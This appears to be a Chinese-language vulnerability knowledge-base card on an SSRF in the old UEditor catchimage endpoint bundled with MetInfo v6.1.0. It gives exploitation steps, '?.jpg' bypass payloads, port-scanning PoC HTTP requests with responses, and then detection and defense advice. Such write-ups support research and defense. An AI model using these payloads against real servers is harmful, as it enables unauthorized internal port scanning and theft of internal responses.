---
id: web-generic-ssrf-metinfo-ueditor-catchimage-getheaders-port-oracle
title: MetInfo v6.1.0 内置旧版 UEditor catchimage SSRF：source[] 走 saveRemote，http://127.0.0.1:80/?.jpg 绕过校验，get_headers 当端口探测 oracle
type: scenario
domain: web
path: web/generic/ssrf
technique: metinfo-ueditor-catchimage-saveremote-ssrf-port-oracle
tags:
- ssrf
- ueditor
- metinfo
- php
- catchimage
- saveremote
- port-scan
- get-headers
- cms
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1436
  verified_at: '2026-12-20T19:04:54+08:00'
  notes: 已对照原文与 9 张图核对：controller.php action=catchimage → action_crawler.php → Uploader::__construct(type=remote) → saveRemote()；http 开头校验、get_headers 200/OK 死链检测、strrchr 后缀 allowFiles 校验、Content-Type 含 image 反而报错、readfile(follow_location=false)；source[]=http://127.0.0.1:888888/?.jpg 回『链接不可用』、:80 回 SUCCESS 落盘 1535033681634138.jpg size 6499 均与图 08/09 截图一致。affected_versions 核查：原文只给出分析的源码目录 MetInfo_v6.1.0，未明确声明受影响版本/区间（6.1.0 为源码包/测试对象版本），已按规则 kb set-versions --clear 移除。dedup_review 复核与 UEditor 1.4.3.3 DNS 重绑定卡（校验逻辑/绕过不同）及 j2eefast 等候选确实不同（未实测）
url: /docs/web/generic/ssrf/web-generic-ssrf-metinfo-ueditor-catchimage-getheaders-port-oracle/
draft: false
kb_aliases:
- MetInfo SSRF
- UEditor catchimage SSRF
- Uploader.class.php saveRemote SSRF
- controller.php action=catchimage
- source[] SSRF
- UEditor 端口扫描
- action_crawler.php SSRF
---

## 一句话结论

MetInfo v6.1.0 自带一套旧版 UEditor PHP 插件，未启用鉴权的 `app/app/ueditor/php/controller.php?action=catchimage` 会把 `source[]` 的 URL 交给 `Uploader.class.php` 的 `saveRemote()` 在服务端请求：代码只校验「以 http 开头 → `get_headers()` 返回 200 OK → URL 最后一个 `.` 后缀在 `allowFiles` 里 → Content-Type 校验（该版本代码为命中 `image` 反而报错）」，随后 `readfile($imgUrl)` 抓取内容并落盘到上传目录。用 `http://127.0.0.1:80/?.jpg` 这种「query 以 `?.jpg` 结尾」的 URL 可同时满足 http 开头与 `.jpg` 后缀校验，从而对内网/回环地址发起请求；`get_headers()` 的成败让响应直接区分端口开/关（关闭 → `链接不可用`，开启 → `SUCCESS` 并返回落盘文件 URL），可拿来做端口扫描，也能把内部 HTTP 响应抓下来当图片读取。

## 原理

- **入口链路**：`controller.php` 读 `config.json` 后按 `$_GET['action']` 分发，`case 'catchimage'` 时 `include("action_crawler.php")`；`action_crawler.php` 再 `include("Uploader.class.php")` 并用 `type = "remote"` 构造 Uploader；`Uploader::__construct($fileField, $config, $type)` 中 `if ($type == "remote") { $this->saveRemote(); }` 才进入漏洞分支。
- **saveRemote() 的校验（原文截图代码）**：
  1. `$imgUrl = htmlspecialchars($this->fileField); $imgUrl = str_replace("&amp;", "&", $imgUrl);`
  2. `if (strpos($imgUrl, "http") !== 0) { ERROR_HTTP_LINK; return; }` —— URL 必须以 `http` 开头；
  3. `$heads = get_headers($imgUrl); if (!(stristr($heads[0], "200") && stristr($heads[0], "OK"))) { ERROR_DEAD_LINK; return; }` —— 服务端先发一次请求确认「活着且 200 OK」；
  4. `$fileType = strtolower(strrchr($imgUrl, '.')); if (!in_array($fileType, $this->config['allowFiles']) || stristr($heads['Content-Type'], "image")) { ERROR_HTTP_CONTENTTYPE; return; }` —— 取 URL 最后一个 `.` 后的串做扩展名白名单；注意该旧版代码是「Content-Type 含 image 才报错」，非图片响应（如内网 HTML 页）可通过；
  5. `ob_start(); $context = stream_context_create(array('http'=>array('follow_location'=>false))); readfile($imgUrl, false, $context); $img = ob_get_contents(); ob_end_clean();` —— 第二次请求并把响应体当图片保存（不跟随重定向）。
- **校验为何可绕**：
  - 必须是 `http://` 开头且走 `get_headers` 200 校验，但并没限制目标是内网/回环地址（不像新版 UEditor 那样加 `gethostbyname` 私网 IP 检查）；
  - 扩展名用 `strrchr($imgUrl, '.')` 取「最后一个点之后」的整个串来判断，于是把 URL 写成 `http://127.0.0.1:80/?.jpg`：`strrchr` 得到 `.jpg`（白名单通过），而实际请求路径是 `/?`（query 为 `.jpg`），请求的是该端口根路径的首页内容；
  - `get_headers()` 会对目标端口发起真实连接，端口关闭时拿不到 200/OK → 返回 `链接不可用`，端口开放并返回 200 时进入后续流程 → 天然端口探测 oracle；
  - 成功后 `readfile` 抓回的响应体被保存为图片（`/ueditor/php/upload/image/<日期>/<随机名>.jpg`），响应 JSON 返回该 URL，可作为有限回显。
- **原文验证**：向 `controller.php?action=catchimage` POST `source[]=http://127.0.0.1:888888/?.jpg`（未开放端口）得到 `{"state":"SUCCESS","list":[{"state":"链接不可用",...}]}`；改 `source[]=http://127.0.0.1:80/?.jpg` 得到 `state: SUCCESS` 与落盘文件 `url: /ueditor/php/upload/image/20180823/1535033681634138.jpg`、`size: 6499`、`source: http://127.0.0.1:80/?.jpg`——说明 80 端口开放且内容已被抓下来保存。
- **背景**：该插件来自旧版 UEditor（action_crawler.php 头部注明 2014-04-14），新版 UEditor 已修复（作者复看最新版发现已补上校验），但 MetInfo v6.1.0 仍内置旧文件，属于「CMS 默认组件自带旧洞」。

## 触发条件

- 目标为 MetInfo v6.1.0（其 `app/app/ueditor/php/` 下的旧版 UEditor PHP 插件）。
- `app/app/ueditor/php/controller.php?action=catchimage` 可访问（原文 PoC 未带任何 Cookie/鉴权头，直接 POST）。
- 请求参数可传数组 `source[]`（`fileField` 来自该参数并由 `type = "remote"` 构造）。
- 目标 PHP 启用 `allow_url_fopen`/`get_headers`/`readfile` 的 HTTP 包装器（默认开启）。
- 内网/回环存在可达的 HTTP 服务或要探测的端口。

## 利用步骤

1. 访问/探测 `app/app/ueditor/php/controller.php?action=catchimage`，确认路由存在（可先 `source[]=http://外网可达地址/a.jpg` 看是否返回 SUCCESS 或错误信息）。
2. 端口扫描：对目标内网 IP:端口 构造 `source[]=http://<ip>:<port>/?.jpg` POST；响应 `state` 为「链接不可用」→ 端口关闭/无响应；返回 `SUCCESS` 且带 `url`/`size` → 端口开放并被抓到内容。
3. 抓取内网 HTTP 页面/接口：同法把 `source[]` 指向内网 URL（保证 URL 最后一个 `.` 后是 `jpg` 等白名单后缀：在 query 里拼 `?.jpg` 或 `&x=.jpg` 即可），响应体落在上传目录，访问返回的 `url` 读取。
4. 结合 `follow_location=false`（不跟随 302）与 Content-Type 校验的怪癖，优先选返回非 image Content-Type（HTML/JSON）的内部服务。
5. 汇总端口开放结果与抓到的内网响应，报告/继续深入（如内网后台、其他服务）。

## PoC

```http
POST /app/app/ueditor/php/controller.php?action=catchimage HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

source[]=http://127.0.0.1:888888/?.jpg
```
```json
{"state":"SUCCESS","list":[{"state":"链接不可用","url":null,"size":null,"title":"","original":"","source":"http://127.0.0.1:888888/?.jpg"}]}
```

```http
POST /app/app/ueditor/php/controller.php?action=catchimage HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

source[]=http://127.0.0.1:80/?.jpg
```
```json
{"state":"SUCCESS","list":[{"state":"SUCCESS",
  "url":"/ueditor/php/upload/image/20180823/1535033681634138.jpg",
  "size":6499,"title":"1535033681634138.jpg","original":"?.jpg",
  "source":"http://127.0.0.1:80/?.jpg"}]}
```

说明：以上为原文 Postman 截图请求/响应的占位符化（原文路径含实际站点目录，已省略）；原文未给出后续利用，PoC 未在本地执行。

## 变体与关联

- UEditor PHP 1.4.3.3 catchimage 的 DNS 重绑定 SSRF（新版代码加了 `gethostbyname` 私网校验 + 要求 image Content-Type）：[[web-generic-ssrf-ueditor-php-1433-catchimage-dns-rebinding-triple-resolution]] —— 与本卡同入口（catchimage/saveRemote）但版本、校验逻辑、绕过手法（DNS 重绑定 vs 无 IP 校验 + `?.jpg`）都不同。
- 集成 UEditor 的 catchimage SSRF（十进制 IP 绕 catcherLocalDomain）：[[web-generic-ssrf-j2eefast-ueditor-catchimage]]
- UEditor catchimage 抓云元数据：[[cloud-metadata-ueditor-catchimage-aliyun-ram-credential]]
- UEditor .NET catchimage 写 webshell：[[web-generic-file-upload-ueditor-net-catchimage-source-remote-write-aspx]]
- MetInfo 其他漏洞：[[web-php-metinfo-dodelete-zip-backslash-unlink-traversal]]、[[web-generic-xss-metinfo-var-overwrite-url-array-met-adminfile-stored-xss]]
- 边界：新版 UEditor 已修复；`get_headers` 依赖 200/OK 响应头，目标端口若返回非 200（如 404/403）会被判死链；`allow_url_fopen` 关闭或无 HTTP 包装器时 readfile 失效。

## 检测与防御

- 升级 MetInfo，删除/替换 `app/app/ueditor/php` 下的旧版 UEditor 文件，或限制 `controller.php` 仅管理员可用。
- 对 `action=catchimage` 的 `source[]` 做协议/主机白名单与私网 IP 过滤（解析后校验 IP，并固定解析结果给后续请求），禁止回环/内网/元数据地址；禁止 URL 以 `?.ext` 之类伪装后缀。
- 监控：WAF 对 `controller.php?action=catchimage` 的可疑 `source[]`（127.0.0.1、内网段、非图片后缀）告警；对 `get_headers`/`readfile` 发起的内网连接做出站审计。
- 检测信号：同一客户端短时间内以不同端口号 POST 同一 catchimage 接口（端口扫描特征）；上传目录出现来源为内网 URL 的 .jpg。
